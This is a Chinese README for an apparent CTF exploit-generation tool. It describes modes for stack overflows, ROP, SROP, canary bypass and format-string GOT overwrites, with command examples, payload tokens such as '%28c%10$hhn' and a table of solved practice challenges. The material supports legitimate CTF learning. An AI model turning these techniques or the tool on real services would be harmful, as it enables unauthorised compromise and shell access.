# autoexp — 五阶段 Pwn 脚本生成与验证

状态：**本地 PASS**（UTM Ubuntu 22.04 / amd64，2026-11-16）。远程、堆题未验证。

## 五阶段

| 阶段 | 做什么 | 输出 |
|---|---|---|
| 1 recon | 架构 / PIE / Canary / NX / RELRO / 危险 PLT 函数 | STAGE 1 行 |
| 2 offset | gdb + cyclic 实测 buf → ret | `padding=N` |
| 3 address | 符号表 / ROP 搜索 / libc 泄漏 / PIE 部分覆写 | `mode=... symbol=...` |
| 4 primitive | 生成脚本，本地 CHECK 劫持控制流 | `[OK] align/delta=...` |
| 5 target | shell marker / id | `PASS` 或 gdb 取证 |

失败时打印 `[DIAG] reason=...`，并给下一步建议：

- `offset`：RIP 是 cyclic pattern
- `alignment/libc`：栈相位或目标地址错误
- `target-reached`：已跳到目标但没拿到 shell
- `no-crash`：payload 没触发

## 模式

| 模式 | 适用 | 关键条件 |
|---|---|---|
| `ret2win` | 有 win/backdoor 类符号的非 PIE 栈题 | 自动试 0/1/2 个 ret |
| `ret2libc` | 无 win、有 `pop rdi; ret`、有匹配 libc | 泄漏 puts 后算基址；两阶段相位相反；`--return-sym` 可把回跳目标从 main 换成 repeater |
| `ret2one_gadget` | 无 win、有 `pop rdi; ret`、有匹配 libc、64 位 | 泄漏 puts 后算基址，逐个试 `one_gadget --raw` 的偏移直跳 execve；每个偏移的约束打印在日志里（只打印，不预判）；需先装 one_gadget（`gem install one_gadget`）；`--libc` 必给，或自动扫描本地 libc；不在 `--mode auto` 里 |
| `ret2csu` | 非 PIE amd64、无 `pop rdi`、有 `__libc_csu_init` | 自动找 pop/call 段；csu 调 `read(0,bss,len)` 写 `/bin/sh`，再调 `system(bss)` |
| `srop` | 有 `pop rax; syscall`、固定可写 DATA、能读第二阶段 | 两次 SROP，靠 f1.rsp 指向 DATA+STAGE2_OFF 做栈迁移；`--pop-rax/--syscall/--srop-data/--stage2-offset` |
| `pie-partial` | PIE 无泄漏，溢出函数由 main 调用 | **必须 read 型输入**；gets 的 `\x00` 会破坏第 3 字节；需多次重试基址窗口；无符号时可用 `--target-offset` 给目标函数静态偏移 |
| `pie-leak-fmt` | PIE + `printf(buf)` 循环，无溢出也能打 | `%p` 扫栈 → 用 call 下一条地址反推 base → `fmtstr_payload` 改 GOT；需 Partial/No RELRO |
| `fmt-leak-win` | printf 参数里直接带 win/guard，随后按长度读 payload | `--win-idx` 泄漏 win；`--guard-idx/--guard-offset` 保留 guard 槽；`--padding` 到 saved RIP |
| `strlen-append` | 菜单两次 read，第二次从 `buf+strlen(buf)` 追加 | 第一次 `read` 长度、`--saved-rip-offset`、菜单数字与提示；自动试 `pad = saved_rip - strlen` |
| `fmtstr` | 非 PIE，`printf(buf)` 直出 | 自动探参数偏移；`--write-size byte/short/int/long`、`--numbwritten`；需要 printf GOT + system |
| `fmt-write` | 任意地址写（改全局变量/判断条件） | `--write-addr/--write-value/--write-offset`；内部 `fmtstr_payload`，不要求有 system |
| `fmt-two-stage` | 两阶段 GOT 写，重置一轮再改目标 | `--fmt-offset` + `--first-got/--first-sym`（默认 puts→main）+ `--second-got/--second-sym`（默认 printf→system） |
| `fmt-menu` | 菜单里 1=输入格式串、2=触发，先泄漏 libc 再改 GOT | `--menu-prompt/--menu-choose/--menu-trigger` + `--leak-fmt/--leak-sym/--leak-adjust` + `--libc` + `--target-got/--target-sym` |
| `fmt-bytewise` | 逐字节/半字写 GOT+栈（playfmt 样板） | `--libc` + `--leak-fmt/--libc-sym/--libc-adjust/--stack-adjust` + `--ptr-idx1/--ptr-idx2/--half-base` |
| `fmt-one-shot` | 一行双写（xman 样板，strtok 拆两个 printf token） | `--fmt-token1/--fmt-token2/--separator` + `--tries`；建议用 patchelf 指向 2.23 loader |
| `fmt-login` | 登录 + 逐字节 GOT/栈（SWPUCTF 样板） | `--libc` + 登录提示 + `--leak-fmt/--stack-fmt` + `--libc-adjust/--stack-adjust` + `--ptr-idx1/--ptr-idx2/--byte-base` |
| `canary-fmt` | Canary + `printf(buf)`（非 PIE 或有符号） | 自动试 `%N$p`，取低字节为 0 的值；payload = pad + canary + rbp + [ret] + win |
| `canary-s-pie` | Canary + PIE + 程序把输入当字符串打印 | 多写 1 字节覆盖 canary 的 null，`%s` 带出 7 字节；再 1 字节部分覆写 |
| `canary-got` | Canary + `printf(buf)`，可改写 `__stack_chk_fail@got` | 先把 GOT 写成目标函数，再破坏 canary 触发 |
| `fork-canary` | fork 服务 + Canary | 一个子进程泄漏 canary，下一个子进程复用；banner 需累积搜索 |
| `seccomp-orw` | 64 位、execve 被禁、有 pop rax/rdi/rsi/rdx + syscall | open/read/write ROP；payload 超过 read 长度会明确报“需要 staging” |
| `canary-ret2libc` | Canary + 格式串泄漏 + put/read，无 win 函数 | 泄漏 canary → 泄漏 puts → 回 main → system（babyrop2 实测） |
| `fmt-libc32` | 32 位 fmt 泄漏 libc + GOT 写 | `--fmt-base` 非 0 时直接用 `fmtstr_payload(该下标,...)`；`--fmt-prefix 0` 表示没有 `Repeater:` 前缀，命令行不加 `;` |

## 用法

```bash
python3 autoexp.py ./pwn --auto-pad
python3 autoexp.py ./pwn --auto-pad --run
python3 autoexp.py ./pwn --auto-pad --libc ./libc.so.6 --run
python3 autoexp.py ./pwn --mode ret2csu --auto-pad --run
python3 autoexp.py ./pwn --mode ret2libc --padding 216 --libc ./libc-2.23.buu.so \
  --return-sym repeater --loader .../2.23/amd64/ld-linux-x86-64.so.2 \
  --libdir .../2.23/amd64 --run
python3 autoexp.py ./pwn --mode srop --padding 136 --pop-rax 0x401032 --syscall 0x401033 \
  --srop-data 0x402000 --stage2-offset 0x200 --srop-read-len 0x400 --run
python3 autoexp.py ./pwn --mode pie-partial --auto-pad --run
python3 autoexp.py ./pwn --mode pie-leak-fmt --target-got printf --target-sym system --run
python3 autoexp.py ./pwn --mode pie-leak-fmt --leak-idx 43 --fmt-idx 6 --run
python3 autoexp.py ./pwn --mode fmt-leak-win --padding 88 --win-idx 6 \
  --guard-idx 5 --guard-offset 0x40 \
  --leak-prompt "guarded echo> " --length-prompt "Payload length: " \
  --payload-prompt "payload> " --success "flag{" --run
python3 autoexp.py ./pwn --mode fmtstr --run
python3 autoexp.py ./pwn --mode fmtstr --write-size short --numbwritten 0 --run
python3 autoexp.py ./pwn --mode fmtstr --write-size byte --numbwritten 10 --run
# fmt-libc32：有 Repeater 前缀（axb）用默认；无前缀（easyfmt）用 --fmt-prefix 0 + --fmt-base
python3 autoexp.py ./axb_2019_fmt32 --mode fmt-libc32 --libc ./libc-2.23.so \
  --fmt-prompt "Please tell me:" --loader .../2.23/i386/ld-linux.so.2 \
  --libdir .../2.23/i386/lib --run
python3 autoexp.py ./easyfmt --mode fmt-libc32 --libc .../2.23/i386/lib/libc.so.6 \
  --fmt-got-sym printf --fmt-write-got printf --fmt-leak-idx 7 --fmt-leak-pad 4 \
  --fmt-prefix 0 --fmt-base 6 --write-size short \
  --fmt-prompt $'Do you know repeater?\n' \
  --loader .../2.23/i386/ld-linux.so.2 --libdir .../2.23/i386/lib --run

# 任意地址写：改全局变量/判断条件
python3 autoexp.py ./jarvisoj_fm --mode fmt-write \
  --write-addr 0x804a02c --write-value 4 --write-offset 11 \
  --loader /mnt/work-host/题型/libc/2.23/i386/ld-linux.so.2 \
  --libdir /mnt/work-host/题型/libc/2.23/i386/lib --run

# 两阶段 GOT：puts→main，printf→system
python3 autoexp.py ./pwn --mode fmt-two-stage --fmt-offset 6 \
  --first-got puts --first-sym main \
  --second-got printf --second-sym system --run

# 菜单 fmt：actf_2019_onerepeater
python3 autoexp.py ./ACTF_2019_OneRepeater --mode fmt-menu \
  --fmt-offset 16 --leak-fmt "%2\$p" --leak-sym puts --leak-adjust 11 \
  --libc ./libc-2.27.so --target-got printf --target-sym system \
  --write-size short \
  --loader ./ld-2.27.so --libdir . --run

# 逐字节/半字写：playfmt
python3 autoexp.py ./playfmt --mode fmt-bytewise \
  --libc ./libc-2.23.so --target-got printf --target-sym system \
  --loader ./ld-2.23.so --libdir . --run

# 一行双写：xman_2019_format（先 patchelf 到本地 2.23）
# cp xman_2019_format xman_patched
# patchelf --set-interpreter .../ld-2.23.so --set-rpath .../2.23/i386/lib xman_patched
python3 autoexp.py ./xman_patched --mode fmt-one-shot \
  --fmt-token1 "%28c%10\$hhn" --fmt-token2 "%34219c%18\$hn" \
  --tries 30 --cmd "id; echo __PWNED__" --run

# 登录 + 逐字节：SWPUCTF_2019_login
python3 autoexp.py ./SWPUCTF_2019_login --mode fmt-login \
  --libc ./libc-2.27.so --target-got printf --target-sym system \
  --loader ./ld-2.27.so --libdir . --run
```

> `--success` 只填“到达目标且拿到结果时才会出现”的串（如 win 输出的 flag 内容 `flag{`）；不要填目标失败/报错时也会输出的串（如打不开 flag 的提示），否则到达 win 但没拿到 flag 也会判 PASS。生成的脚本本身也会认 `uid=` 和 `flag{...}`，`--success` 为空时只靠这两条。

strlen 追加写 + 菜单：

```bash
python3 autoexp.py ./mrctf2020_easyrop --mode strlen-append \
  --menu-first 2 --menu-second 666 --menu-exit 7 \
  --first-len 0x300 --saved-rip-offset 0x318 \
  --target-addr 0x40072b \
  --first-prompt hehehehehehehe --second-prompt bybybybybybyby \
  --cmd "id; echo __PWNED__" --run
```

- 自动尝试 `pad = saved_rip_offset - strlen`，从 `saved_rip - first_len` 向两侧试；
- `--pad 0x18` 可直接指定；`--strlen 0x300` 可按已知 strlen 算；
- 默认退出后再补一个 `\x00`；不需要时加 `--no-final-null`。

生成脚本运行时：

```bash
python3 exp.py ./pwn                     # 本地：自动试相位后交互
CHECK=1 python3 exp.py ./pwn             # 只验证，不交互
ALIGN=1 HOST=ip PORT=port python3 exp.py ./pwn   # 远程
BIN=./pwn LIBC=./libc.so.6 python3 exp.py        # 覆盖路径
```

## pwnflow：组合流水线

```bash
python3 pwnflow.py ./pwn --padding 23
python3 pwnflow.py ./pwn --libc ./libc.so.6
python3 pwnflow.py ./pwn --remote node4.buuoj.cn:12345
python3 pwnflow.py ./pwn --padding 72 --no-intelpwn   # 跳过 IntelPwn，快
python3 pwnflow.py ./guarded_echo --padding 88 --win-idx 6 --guard-idx 5 \
  --guard-offset 0x40 --leak-prompt "guarded echo> " \
  --length-prompt "Payload length: " --payload-prompt "payload> " \
  --success "flag{"
python3 pwnflow.py ./mrctf2020_easyrop --menu-first 2 --menu-second 666 --menu-exit 7 \
  --first-len 0x300 --saved-rip-offset 0x318 --target-addr 0x40072b \
  --first-prompt hehehehehehehe --second-prompt bybybybybybyby
python3 pwnflow.py ./jarvisoj_fm --write-addr 0x804a02c --write-value 4 --write-offset 11 \
  --loader .../2.23/i386/ld-linux.so.2 --libdir .../2.23/i386/lib
```

流程：IntelPwn 侦察（可选）→ `--libc` 给了文件且 `--loader` 给了（或 libc 旁边有 ld）时，先拷一份 `<二进制>_patched` 并用 patchelf 换解释器、指 rpath，后续试验都用这个副本（每次运行都重新拷一份干净的原二进制，旧副本会被覆盖，不残留上一次失败的 patchelf 结果；patchelf 缺失或失败时打印手动命令、删掉残留副本、继续用原二进制，报告里会记）→ 按保护/符号排候选路线（`fmt-write → strlen-append → seccomp-orw → canary 组（fork-canary、canary-s-pie、canary-fmt、canary-ret2libc、canary-got）→ ret2win → ret2libc → ret2one_gadget → ret2csu → srop → pie-partial → pie-leak-fmt → fmt-leak-win → fmtstr → fmt-libc32`，带条件的分支只在满足条件时加入）→ 排好候选后先做 gadget 清单预检，缺必需 gadget 的候选直接跳过（`[SKIP] <模式>: 缺 …`，srop 只记录不跳过），清单打在 `[GADGET]` 行 → autoexp 生成并本地验证 → 失败自动换下一条 → 写 `exploit_<名字>.py` 和 `pwnflow_<名字>.md`。fmt-two-stage、fmt-menu、fmt-bytewise、fmt-one-shot、fmt-login 没有可靠的自动判定条件，流水线不排它们，需手工 `python3 autoexp.py --mode …`。

## 已验证样例

| 样例 | 模式 | offset | 结果 |
|---|---|---|---|
| rip | ret2win（`fun`） | 23 | PASS（align=1） |
| jarvisoj_level0 | ret2win（`callsystem`） | 136 | PASS（align=1） |
| libc_test | ret2libc | 72 auto-pad | PASS（stage1=0, stage2=1） |
| 自编 csu_test | ret2csu | 40 auto-pad | PASS（csu pop/call 自动发现，read→/bin/sh→system，align=0） |
| rootersctf_2019_srop | srop | 136 | PASS（两次 SROP，f1.rsp 指向 DATA+STAGE2_OFF 做栈迁移，`/bin/sh`，uid=1000） |
| axb_2019_brop64 | ret2libc（`--return-sym repeater`） | 216 | PASS（puts 泄漏 + repeater 二次利用；名字叫 brop，实际有附件，不是盲 BROP） |
| fmt_test | fmtstr | 参数偏移 8 | PASS |
| 自编 fmt_test2 | fmtstr short | 参数偏移 6 | PASS（GOT 写 + uid） |
| jarvisoj_fm | fmt-write | 参数偏移 11 | PASS（x=0x804a02c 写成 4，程序 `system("/bin/sh")`，uid=1000） |
| 自编 fmt_two | fmt-two-stage | 参数偏移 6 | PASS（puts→main，printf→system，uid=1000） |
| actf_2019_onerepeater | fmt-menu | 16 | PASS（`%2$p` 泄漏 puts，改 printf→system，uid=1000） |
| hitcontraining_playfmt | fmt-bytewise | 无 | PASS（`%15$p` 泄漏 libc、`%6$p` 泄漏 rbp，半字写 GOT/栈，uid=1000） |
| xman_2019_format（patched） | fmt-one-shot | 无 | PASS（patchelf 到 2.23；`%28c%10$hhn|%34219c%18$hn`，第 4 次重试命中，uid=1000） |
| SWPUCTF_2019_login | fmt-login | 无 | PASS（`%15$p` 泄漏 libc、`%6$p` 泄漏 ebp，逐字节写 printf@got，uid=1000） |
| pie_read | pie-partial | 72 auto-pad | PASS（delta=8） |
| 自编 pie_fmt | pie-leak-fmt | 无 | PASS（`%43$p` 泄漏 base，`printf@got→system`，输出 uid=1000） |
| 本地 guarded_echo | fmt-leak-win | 88 | PASS（`%6$p` 泄漏 win，保留 `%5$p` guard，0x60 字节 payload） |
| mrctf2020_easyrop | strlen-append | 自动试到 0x18 | PASS（`hehe` 0x300 → `byby` 追加 → `0x40072b` → `uid=1000`） |
| pwn118 | canary-got | 80 | PASS（输出 ctfshow{...}） |
| pwn119 | fork-canary | 100 | PASS（泄漏 canary + shell） |
| 自编 orw_test | seccomp-orw | 40 | PASS（读出 `flag{...}`） |
| bjdctf_2020_babyrop2 | canary-ret2libc | 24 | PASS（canary + puts 泄漏 + system） |
| axb_2019_fmt32 | fmt-libc32 | 无 | PASS（`%9$s` 泄漏 + `strlen@got` 写；`;cmd`） |
| easyfmt | fmt-libc32 + `--fmt-base 6` | 无 | PASS（`%7$s` 泄漏；`printf@got` 写；无前缀时命令不加 `;`） |

`seccomp-orw` 用法（`--max-input` 是漏洞 read 的长度上限）：

```bash
python3 autoexp.py ./pwn --mode seccomp-orw --padding 40 \
  --orw-path flag --max-input 0x400 --run
```

recon 阶段会自动跑 `seccomp-tools dump`：如果 execve 被禁，直接提示“需要 ORW”，不会再浪费一次 shell 尝试。

32 位题用 UTM 已有的 2.23 loader：

```bash
python3 autoexp.py ./pwn118 --mode canary-got --padding 80 --symbol get_flag \
  --got-sym __stack_chk_fail \
  --loader /mnt/work-host/题型/libc/2.23/i386/ld-linux.so.2 \
  --libdir /mnt/work-host/题型/libc/2.23/i386/lib

python3 autoexp.py ./pwn119 --mode fork-canary --padding 100 --symbol backdoor \
  --loader /mnt/work-host/题型/libc/2.23/i386/ld-linux.so.2 \
  --libdir /mnt/work-host/题型/libc/2.23/i386/lib
```

## Canary / PIE 模板来源

对照过的公开模板（不安装，只借鉴写法）：

- [yPin9/Learning-with-Claude · 07-canary-bypass](https://github.com/yPin9/Learning-with-Claude/blob/main/security/binary_exploitation/07-canary-bypass.md)：leak+replay、fork 爆破、`__stack_chk_fail` GOT 劫持
- [D1533/pwn-attacks](https://github.com/D1533/pwn-attacks)：PIE leak + canary leak 的最小样例
- [wgpsec/AboutSecurity · format-string](https://github.com/wgpsec/AboutSecurity/blob/master/skills/ctf/ctf-pwn/references/format-string.md)：`%N$p` 栈偏移参考
- 本地已有模板：`019.babypie/exp.py`（`%s` 越界读）、`030.考核_canary/exp.py`（`%13$p`）、`020.pwn118/exp.py`（`__stack_chk_fail` GOT）、`021.pwn119/exp.py`（fork 泄漏）
以上均为开发机私有题库内的相对路径，不在本仓库；克隆者可忽略，或按自己的题库对应。

## 边界

- PIE 部分覆写只对 read 型输入可靠；gets 会补 `\x00`。
- 格式化字符串：`fmtstr` 仅非 PIE；支持 `--write-size` 和 `--numbwritten`。PIE 用 `pie-leak-fmt`（`%p` 泄漏 base 后改 GOT）或 `fmt-leak-win`（`%N$p` 直接泄漏 win/guard）。输入很短时用 `--leak-idx N --fmt-idx M` 只发一个 `%N$p`。
- 复杂 fmt（菜单多阶段、逐字节 GOT+栈、一行双写）仍以手工/方法卡为主：Obsidian 笔记 `知识点/格式化字符串漏洞/复杂fmt方法卡.md`（开发机内路径，不在仓库）。
- `fmt-write` 只负责生成一次 `fmtstr_payload`；如果目标写完后还要走菜单/多轮，先手工确认流程。`--write-offset` 是 buf 起始的参数下标，换程序必须重测。
- `fmt-two-stage` 只支持非 PIE，且要求两轮在同一进程内；`puts@got→main` 后必须真的还有机会触发/回到 main，否则第一步可能没有意义。
- `fmt-menu` 依赖题目菜单协议；`--menu-prompt`、`--menu-choose`、`--menu-trigger`、`--input-prompt` 都要按目标改。`--leak-adjust` 是 `leak - adjust - libc.sym[leak_sym]` 的题目偏移。
- `fmt-bytewise` 当前按 `hitcontraining_playfmt` 的栈指针布局实现：`%15$p` 泄漏 `__libc_start_main+247`、`%6$p` 泄漏 `rbp+0x10`，然后半字写 `rbp±4` 与 `printf@got±2`。换题要改 `--ptr-idx1/--ptr-idx2/--half-base/--stack-adjust`，不能当通用模板。
- `fmt-one-shot` 是 xman 类的双 token 模板：`strtok("|")` 拆成两次 `printf`。它依赖栈上已有地址，**不同 ASLR 可能命中/不中**，用 `--tries` 重试；建议先 `patchelf --set-interpreter/--set-rpath` 指向本地 2.23 loader，模拟远程环境后再跑。
- `fmt-login` 绑定 SWPUCTF 的登录协议：name/password/`Try again!`，`%15$p` 泄漏 `__libc_start_main+241`、`%6$p` 泄漏 `rbp+0x10`，然后 10 次 `%hhn` 调整 GOT/栈，最后 3 个字节写 system。换题要改提示符、泄漏下标、`--login-adjust`、`--byte-base`。
- `fmt-libc32`：`--fmt-prefix` 是程序在 `printf` 前输出的固定前缀长度（如 `Repeater:`=9）；为 0 时命令不加 `;`。`--fmt-base` 非 0 时直接用 `fmtstr_payload(base,{got:system},write_size=...)`，避免手工地址对齐。`--fmt-prompt` 若 banner 带换行，值里要包含 `\n`。
- `pie-leak-fmt` 的本地方法来源（均为开发机 Obsidian/题库内路径，不在仓库）：`知识点/地址_链接_泄露/信息泄露与地址解析.md`、`wp/栈与控制流/echo_overflow_wp.md`、`wp_simple.md`；其中 `0x12b3`、`data[64:80]` 是样本值，不能照抄。
- `fmt-leak-win` 的本地来源：`guarded_echo`（`printf` 直接把 guard/win 当参数传，`%5$p`/`%6$p` 白给泄漏；长度读取前必须保留 guard 槽）。提示符、下标和 padding 都是题目属性。
- `strlen-append` 的本地来源：`mrctf2020_easyrop`（`hehe` 读 0x300 → `byby` 从 `buf+strlen` 追加 → `0x40072b` 中段入口）。公开远程 WP 的 pad 是 0x12，本地 VM 是 0x18；差值来自 `strlen` 越界扫描到的栈字节。**必须让工具/脚本重新测，不能抄 WP。**
- ret2libc 要求 `pop rdi; ret`；libc 版本必须匹配。`--return-sym` 默认 `main`；像 `axb_2019_brop64` 这种回跳点是 `repeater` 的题要显式指定。`read_leak` 现在会跳过 banner/提示行，只接受页对齐且低 12 位匹配 puts 的行。
- ret2csu 目前只支持非 PIE amd64，且需要 `read`+`system` 已导入；csu call 段固定按 `mov rdx,r14; mov rsi,r13; mov edi,r12d; call [r15+rbx*8]` 识别。第一次 read 的长度必须能容纳整条 csu 链。
- `srop` 当前按 rootersctf 的两阶段样板：`f1` 恢复 `read(0,DATA,0x400)`，`f1.rbp/rsp=DATA+0x200`，靠 `f1.rsp` 指向 `DATA+STAGE2_OFF` 做栈迁移；`f2` 恢复 `execve(DATA,0,0)`。需要固定可写 DATA 和能放完整 frame 的输入长度。
- 堆题不生成。
- Zeratool 不作为依赖：实测 padding 少 8 字节。

## libc 版本选择（--libc-ver）

`--libc-ver` 优先用 autoexp.py 同目录的 `libc-offsets.json`（仓库自带）按版本关键字选 libc，并自动在本机找
`puts/system//bin/sh` 三个符号都匹配的文件；找不到或版本太模糊会直接报错，不猜。

```bash
python3 autoexp.py ./pwn --mode ret2libc --libc-ver 2.31-0ubuntu9.9 \
  --loader /mnt/work-host/题型/libc/2.31/amd64/ld-2.31.so \
  --libdir /mnt/work-host/题型/libc/2.31/amd64 --run

python3 autoexp.py ./pwn --mode ret2libc --libc-ver 2.23-0ubuntu10 --auto-pad --run
```

- 版本写太短（如 `2.31`）命中多个不同构建会报错，要写完整；
- 32 位要带 `_i386` 区分原生 i386 与 `libc6-i386`（如 `2.23-0ubuntu11.3_i386`）；
- 查库：`libc_ver.py list` / `show <版本>` / `find --leak 0x...`。

## i386 ret2libc（2026-11-17）

`--mode ret2libc` 现在按架构选模板：

- amd64：`pop rdi` 链；
- i386：cdecl 链 `[泄漏函数][返回地址][参数...]`，泄漏函数自动从
  `puts/write/printf/read` 里挑一个同时有 PLT/GOT 的（write 用 `1,got,4`）；
- 泄漏读取按字节窗口扫描，不假定一定有换行；两阶段都试 `0/1/2` 个 `ret`。

回归（本地 PASS）：

```bash
python3 autoexp.py level3 --mode ret2libc --padding 140 --libc-ver 2.23-0ubuntu11.3_i386 \
  --loader .../2.23/i386/ld-2.23.so --libdir .../2.23/i386 --run
python3 autoexp.py stack1 --mode ret2libc --padding 13 --libc-ver 2.23-0ubuntu11.3_i386 \
  --loader .../2.23/i386/ld-2.23.so --libdir .../2.23/i386 --run
```

注意：`pwn2_sctf_2016` 需要先发 `-1` 绕过长度检查、`[OGeek]babyrop` 需要 `\x00` 校验绕过，
这两个前置交互仍不在通用模板里。

## 2026-11-22 新增参数与修复

- `--pre-wait` / `--pre-send`（ret2libc）：发 payload 前的预交互，可重复、成对使用。生成的脚本先按顺序 `recvuntil(--pre-wait)` 再 `send(--pre-send)`，适合发 payload 前要先过菜单/提示的题（示例，按题目提示改）：

  ```bash
  python3 autoexp.py ./pwn --mode ret2libc --auto-pad --libc ./libc.so.6 \
    --pre-wait "menu> " --pre-send "1\n" --run
  ```

- `--target-offset`：pie-partial 没有 `--symbol` 时，用目标函数的静态偏移代替符号；strlen-append 里配合 `--symbol` 使用，目标 = 符号 + 偏移。pie-partial 两者都不给会直接退出（示例里的偏移是占位写法，实测填目标函数在二进制里的静态偏移）：

  ```bash
  python3 autoexp.py ./pwn --mode pie-partial --auto-pad --target-offset 0x1234 --run
  ```

- ret2libc 找不到 `pop rdi; ret` 时直接报错退出，提示改 `--mode ret2csu/srop` 或手工，不再抛 TypeError。
- `seccomp_check` 的 execve 判定只看 `seccomp-tools dump` 的文本（ALLOW + execve/0x3b），不看进程退出码，退出码 255 不再误判为 allowed。

以上四项只核对过代码，未在 VM 里重跑验证。
